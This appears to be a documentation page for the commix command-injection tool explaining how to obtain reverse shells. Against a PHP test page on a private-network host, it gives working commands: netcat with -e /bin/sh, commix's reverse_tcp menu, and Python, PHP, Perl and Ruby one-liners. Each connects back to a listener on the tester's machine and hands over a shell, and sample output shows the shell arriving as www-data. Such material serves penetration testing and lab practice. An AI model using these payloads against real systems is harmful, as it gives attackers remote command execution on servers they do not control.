### Reverse Shells
#### 1. Netcat (nc) reverse shell

**Step 1. Set up a netcat reverse shell.**

In a shell on your machine run `nc -lvp 1234` to begin listening to inbound connections on port 1234. 
```
root@kali:~/commix# nc -lvp 1234
listening on [any] 1234 ...
```
**Step 2 Execute netcat via commix.**

In a separate shell, run :

`root@kali:~/commix# python commix.py --url="http://192.168.178.4/cmd/normal.php?addr=127.0.0.1" --os-cmd="nc -e /bin/sh 192.168.178.3 1234"`

or

`root@kali:~/commix# python commix.py --url="http://192.168.178.4/cmd/normal.php?addr=127.0.0.1" --os-cmd="/bin/nc.traditional -e /bin/sh 192.168.178.3 1234"`

or via "**reverse_tcp**" shell option
```
root@kali:~/commix# python commix.py --url="http://192.168.178.4/cmd/normal.php?addr=127.0.0.1" 

[...]
Pseudo-Terminal (type '?' for available options)
commix(os_shell) > reverse_tcp
commix(reverse_tcp) > set LHOST 192.168.178.3
LHOST => 192.168.178.3
commix(reverse_tcp) > set LPORT 1234
LPORT => 1234
   
  ---[ Reverse TCP shells ]---     
  Type '1' to use a Netcat reverse TCP shell.
  Type '2' for other reverse TCP shells.

commix(reverse_tcp) > 1

  ---[ Unix-like targets ]--- 
  Type '1' to use the default Netcat on target host.
  Type '2' to use Netcat for Busybox on target host.
  Type '3' to use Netcat-Traditional on target host. 

commix(reverse_tcp_netcat) > 3
```


**Step 3. Enjoy netcat reverse shell.**
```
root@kali:~/commix# nc -lvp 1234
listening on [any] 1234 ...
connect to [192.168.178.3] from debian [192.168.178.4] 36746
whoami
www-data
```

#### 2. Netcat-without-netcat reverse shell
In the following examples _(which are inspired by Pentestmonkey's post "[Reverse Shell Cheat Sheet](http://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)")_ we're setting up reverse shells to netcat, without using netcat!! Feel free to add your suggestions!

**Step 1. Set up a netcat reverse shell.**

In a shell on your machine run `nc -lvp 1234` to begin listening to inbound connections on port 1234. 
```
root@kali:~/commix# nc -lvp 1234
listening on [any] 1234 ...
```

**Step 2. Choose one of the following netcat-without-netcat reverse shell payloads.**

Execute one of the following netcat-without-netcat reverse shell payloads through commix as a command _(i.e via the "--os-cmd" option)_:

**1. Python-reverse-shell:**

`python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"192.168.178.3\",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'`


**2. PHP-reverse-shell:**

`php -r '\$sock=fsockopen(\"192.168.178.3\",1234);exec(\"/bin/sh -i <%263 >%263 2>%263\");'`


**3. Perl-reverse-shell:**

`perl -e 'use Socket;\$i=\"192.168.178.3\";\$p=1234;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\$p,inet_aton(\$i)))){open(STDIN,\">%26S\");open(STDOUT,\">%26S\");open(STDERR,\">%26S\");exec(\"/bin/sh -i\");};'`


**4. Ruby-reverse-shell:**

`ruby -rsocket -e 'exit if fork;c=TCPSocket.new(\"192.168.178.3\",1234);while(cmd=c.gets);IO.popen(cmd,\"r\"){|io|c.print io.read}end'`

Let's suppose that you want a reverse shell on ip "192.168.178.3" and on port "1234" with Python-reverse-shell. Just type in a separate shell the following command :

`root@kali:~/Desktop/commix# python commix.py --url="http://192.168.178.4/commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --os-cmd="python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"192.168.178.3\",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"
`

**Step 3. Enjoy your netcat-without-netcat reverse shell.**
```
root@kali:~# nc -lvp 1234
listening on [any] 1234 ...
connect to [192.168.178.3] from debian [192.168.178.4] 43712
/bin/sh: 0: can't access tty; job control turned off
$ whoami
www-data
```